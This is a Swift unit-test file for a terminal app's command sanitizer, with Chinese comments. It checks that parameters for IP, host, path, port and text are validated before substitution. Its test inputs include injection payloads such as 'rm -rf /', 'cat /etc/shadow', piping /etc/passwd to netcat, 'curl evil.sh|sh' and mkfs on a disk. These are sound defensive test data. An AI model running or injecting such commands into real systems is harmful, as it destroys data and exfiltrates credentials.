import XCTest
@testable import TermFlow

// MARK: - 命令中心测试 3：参数安全校验（任务书测试 15 + §7 参数白名单）
//
// 四层防线：长度限制 → 控制字符拒绝 → 类型白名单 → Shell/CLI 元字符双防线。
// 校验失败返回 nil，绝不生成半成品命令。

final class CommandSanitizerTests: XCTestCase {

    // MARK: 类型白名单

    func testIPv4Whitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("192.168.1.1", type: .ip))
        XCTAssertNotNil(CommandSanitizer.sanitize("0.0.0.0", type: .ip))
        XCTAssertNotNil(CommandSanitizer.sanitize("255.255.255.255", type: .ip))
        // 段值越界
        XCTAssertNil(CommandSanitizer.sanitize("256.1.1.1", type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize("1.2.3", type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize("1.2.3.4.5", type: .ip))
        // 前导零（八进制歧义）
        XCTAssertNil(CommandSanitizer.sanitize("01.2.3.4", type: .ip))
        // 注入尝试
        XCTAssertNil(CommandSanitizer.sanitize("8.8.8.8; rm -rf /", type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize("8.8.8.8 && cat /etc/shadow", type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize("1.1.1.1`id`", type: .ip))
    }

    func testIPv6Whitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("fe80::1", type: .ip))
        XCTAssertNotNil(CommandSanitizer.sanitize("2001:db8::8a2e:370:7334", type: .ip))
        XCTAssertNotNil(CommandSanitizer.sanitize("::1", type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize(":::", type: .ip), ":: 缩写只允许一次"
        )
        XCTAssertNil(CommandSanitizer.sanitize("fe80::zzzz", type: .ip), "非十六进制组")
        XCTAssertNil(CommandSanitizer.sanitize("fe80::1; reboot", type: .ip))
    }

    func testHostWhitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("db.internal.example.com", type: .host))
        XCTAssertNotNil(CommandSanitizer.sanitize("web-01", type: .host))
        XCTAssertNil(CommandSanitizer.sanitize("host; shutdown", type: .host))
        XCTAssertNil(CommandSanitizer.sanitize("host\nwhoami", type: .host), "换行拒绝"
        )
        XCTAssertNil(CommandSanitizer.sanitize("$(whoami).example.com", type: .host))
    }

    func testServiceNameWhitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("nginx", type: .serviceName))
        XCTAssertNotNil(CommandSanitizer.sanitize("user@1000.service", type: .serviceName))
        XCTAssertNil(CommandSanitizer.sanitize("nginx; systemctl stop sshd", type: .serviceName))
        XCTAssertNil(CommandSanitizer.sanitize("nginx.service ", type: .serviceName), "首尾空格由调用方修剪后仍需通过白名单"
        )
    }

    func testPathWhitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("/var/log", type: .path))
        XCTAssertNotNil(CommandSanitizer.sanitize("~/projects/app-v2.1", type: .path))
        XCTAssertNotNil(CommandSanitizer.sanitize("/var/log/syslog,syslog.1", type: .path))
        XCTAssertNil(CommandSanitizer.sanitize("/tmp/x; rm -rf /", type: .path))
        XCTAssertNil(CommandSanitizer.sanitize("/etc/passwd|nc attacker 4444", type: .path))
        XCTAssertNil(CommandSanitizer.sanitize("/tmp/$(reboot)", type: .path))
        XCTAssertNil(CommandSanitizer.sanitize("relative/path", type: .path), "必须以 / 或 ~ 开头")
        XCTAssertNil(CommandSanitizer.sanitize("/tmp/带 空格", type: .path), "未加引号的空格路径拒绝（保守）")
    }

    func testPortWhitelist() {
        XCTAssertNotNil(CommandSanitizer.sanitize("443", type: .port))
        XCTAssertNil(CommandSanitizer.sanitize("0", type: .port))
        XCTAssertNil(CommandSanitizer.sanitize("70000", type: .port))
        XCTAssertNil(CommandSanitizer.sanitize("443;", type: .port))
        XCTAssertNil(CommandSanitizer.sanitize("443 ", type: .port), "尾空格不得通过（端口为纯数字）")
    }

    // MARK: 控制字符与长度

    func testControlCharactersRejectedForAllTypes() {
        let cases: [(String, ParameterType)] = [("192.168.1.1\n", .ip), ("host\t", .host),
                                                 ("/var/log\r", .path), ("443\n", .port)]
        for (value, type) in cases {
            XCTAssertNil(CommandSanitizer.sanitize(value, type: type),
                         "控制字符（\\n/\\r/\\t）在任何类型下都必须拒绝")
        }
    }

    func testLengthLimits() {
        XCTAssertNil(CommandSanitizer.sanitize(String(repeating: "1", count: 46), type: .ip))
        XCTAssertNil(CommandSanitizer.sanitize(String(repeating: "a", count: 254), type: .host))
        XCTAssertNil(CommandSanitizer.sanitize("~/" + String(repeating: "a", count: 300), type: .path))
        XCTAssertNil(CommandSanitizer.sanitize(String(repeating: "a", count: 129), type: .text))
    }

    func testShellMetacharactersSecondLineOfDefense() {
        for forbidden in [";", "|", "&", "$", "`", "(", ")", "<", ">", "\\", "\"", "'"] {
            XCTAssertNil(CommandSanitizer.sanitize("value\(forbidden)x", type: .text),
                         "Shell 元字符 \(forbidden) 即使混过白名单也必须被第二道防线拒绝")
        }
    }

    // v0.31.1：Shell 与网络设备 CLI 独立黑防线档位（默认 mixed 为并集最保守）
    func testGuardContextDifferencesBetweenShellAndNetworkCLI() {
        // % 在 shell 中孤立出现无注入能力（text 白名单允许）→ shell 档放行
        XCTAssertNotNil(CommandSanitizer.sanitize("50%load", type: .text, target: .shell))
        // % 在网络设备 CLI 有语法含义（部分 CLI 特殊字符）→ networkCLI 档拒绝
        XCTAssertNil(CommandSanitizer.sanitize("50%load", type: .text, target: .networkCLI))
        // mixed（目标不明确）：并集最保守 → 拒绝
        XCTAssertNil(CommandSanitizer.sanitize("50%load", type: .text, target: .mixed))

        // shell 档含通配符防御（? 与 [ ] 有意外展开风险）
        XCTAssertNil(CommandSanitizer.sanitize("a?b", type: .text, target: .shell))
        XCTAssertNil(CommandSanitizer.sanitize("a[b]b", type: .text, target: .shell))
        XCTAssertNil(CommandSanitizer.sanitize("a?b", type: .text, target: .networkCLI))

        // 注入载荷在两档均被拒绝（主防线白名单 + 档位黑防线）
        for payload in ["; rm -rf /", "`id`", "$(reboot)", "| nc 1.2.3.4 4444", "&& cat /etc/shadow"] {
            XCTAssertNil(CommandSanitizer.sanitize(payload, type: .text, target: .shell),
                         "Shell 档注入载荷必须拒绝：\(payload)")
            XCTAssertNil(CommandSanitizer.sanitize(payload, type: .text, target: .networkCLI),
                         "CLI 档注入载荷必须拒绝：\(payload)")
        }

        // 环境探测失败（unknown 混合库）时 render 自动走 mixed（最保守）
        let ciscoPreset = try! XCTUnwrap(PresetCommandLibrary.byID("cisco.ios.show-version"))
        XCTAssertEqual(ciscoPreset.parameterGuardContext, .networkCLI)
        let linuxPreset = try! XCTUnwrap(PresetCommandLibrary.byID("linux.posix.uptime"))
        XCTAssertEqual(linuxPreset.parameterGuardContext, .shell)
    }

    // render 注入边界（v0.31.1 补充）：校验/长度/控制字符/档位全链路后才能替换进模板
    func testRenderInjectionBoundaryMatrix() {
        let ping = PresetCommand(id: "test.boundary.ping", name: "ping",
                                 commandTemplate: "ping {IP}",
                                 category: "测试", protocols: [.ssh],
                                 environments: [.linuxPosix], vendors: [.linux],
                                 parameters: [CommandParameter(name: "IP", placeholder: "{IP}",
                                                                type: .ip, description: "")])
        // 合法
        XCTAssertEqual(ping.render(arguments: ["{IP}": "192.168.1.1"]), "ping 192.168.1.1")
        // 注入载荷（无论档位）一律拒绝，不产生任何半成品
        for payload in ["8.8.8.8; shutdown -h now", "1.1.1.1`reboot`", "2.2.2.2$(rm -rf /)",
                        "3.3.3.3|curl evil.sh|sh", "4.4.4.4\n5.5.5.5", "5.5.5.5&&mkfs.ext4 /dev/sda1"] {
            XCTAssertNil(ping.render(arguments: ["{IP}": payload]),
                         "注入载荷必须整体拒绝：\(payload)")
        }
        // 控制字符（回车/换行/制表/DEL）
        for payload in ["1.2.3.4\r", "1.2.3.4\n", "1.2.3.4\t", "1.2.3.4\u{7F}"] {
            XCTAssertNil(ping.render(arguments: ["{IP}": payload]))
        }
        // 长度越界
        XCTAssertNil(ping.render(arguments: ["{IP}": String(repeating: "1.1.1.1", count: 20)]))
        // 空串与缺失
        XCTAssertNil(ping.render(arguments: ["{IP}": ""]))
        XCTAssertNil(ping.render(arguments: [:]))
    }

    func testCLISpecialCharactersRejected() {
        XCTAssertNil(CommandSanitizer.sanitize("show?", type: .text), "? 触发 CLI 在线帮助，必须拒绝")
        XCTAssertNil(CommandSanitizer.sanitize("a%b", type: .text), "部分 CLI 的 % 有特殊语义")
    }

    // MARK: render：校验后再替换，不做原始拼接

    private func makePreset(template: String,
                           parameters: [CommandParameter]) -> PresetCommand {
        PresetCommand(id: "test.render", name: "渲染", commandTemplate: template,
                      category: "测试", protocols: [.ssh], environments: [.linuxPosix],
                      vendors: [.linux], parameters: parameters)
    }

    func testRenderSubstitutesValidArguments() {
        let preset = makePreset(template: "ping {IP}",
                                parameters: [CommandParameter(name: "IP", placeholder: "{IP}",
                                                              type: .ip, description: "")])
        XCTAssertEqual(preset.render(arguments: ["{IP}": "192.168.1.1"]), "ping 192.168.1.1")
    }

    // 测试 15：参数缺失 / 非法时禁止生成命令（不发送）
    func testRenderRejectsMissingRequiredAndInvalidArguments() {
        let preset = makePreset(template: "ping {IP}",
                                parameters: [CommandParameter(name: "IP", placeholder: "{IP}",
                                                              type: .ip, description: "")])
        XCTAssertNil(preset.render(arguments: [:]), "必填参数缺失必须拒绝执行")
        XCTAssertNil(preset.render(arguments: ["{IP}": "8.8.8.8; reboot"]), "注入值必须拒绝")
        XCTAssertNil(preset.render(arguments: ["{IP}": ""]), "空必填值必须拒绝")
    }

    func testRenderRejectsControlCharacterArgument() {
        let preset = makePreset(template: "systemctl status {SERVICE}",
                                parameters: [CommandParameter(name: "服务", placeholder: "{SERVICE}",
                                                              type: .serviceName, description: "")])
        XCTAssertNil(preset.render(arguments: ["{SERVICE}": "nginx\nsystemctl stop sshd"]),
                     "参数带换行的命令注入必须整体拒绝")
    }

    func testRenderLeavesNoPlaceholderBehind() {
        let preset = makePreset(template: "journalctl -u {SERVICE} -n 100",
                                parameters: [CommandParameter(name: "服务", placeholder: "{SERVICE}",
                                                              type: .serviceName, description: "")])
        XCTAssertEqual(preset.render(arguments: ["{SERVICE}": "sshd"]), "journalctl -u sshd -n 100")
        XCTAssertNil(preset.render(arguments: [:]), "缺参不得渲染出残留 {SERVICE} 的命令")
    }

    // 高风险语义（模型层）：risk 与 CLI 权限是独立维度
    func testRiskAndPrivilegeAreIndependentDimensions() {
        let readOnlySensitive = try! XCTUnwrap(PresetCommandLibrary.byID("cisco.ios.show-running-config"))
        XCTAssertEqual(readOnlySensitive.risk, .readOnly)
        XCTAssertTrue(readOnlySensitive.outputSensitivity == .sensitive)
        XCTAssertEqual(readOnlySensitive.requiredCLIMode, .privilegedView,
                       "CLI 权限来自命令自身标注，与风险等级（readOnly）互不推断")

        // 高风险命令 requiresConfirmation（首批无高风险条目，用构造命令验证机制）
        let highRisk = PresetCommand(id: "test.high", name: "高风险测试",
                                      commandTemplate: "reboot",
                                      category: "测试", protocols: [.ssh],
                                      environments: [.linuxPosix], vendors: [.linux],
                                      risk: .high)
        XCTAssertTrue(highRisk.requiresConfirmation, "高风险命令必须执行前二次确认")
        XCTAssertEqual(highRisk.requiredCLIMode, nil, "未标注 CLI 模式的高风险命令不因风险推断出模式要求")

        for preset in PresetCommandLibrary.all where preset.risk != .high {
            XCTAssertFalse(preset.requiresConfirmation)
        }
    }

    func testLegacySnippetSendGuard() {
        XCTAssertTrue(CommandSanitizer.isSafeToSend("uptime && free -h"), "旧命令原文允许（用户自己写的）")
        XCTAssertFalse(CommandSanitizer.isSafeToSend("uptime\nreboot"), "控制字符仍拒绝（防跨行注入）")
    }
}
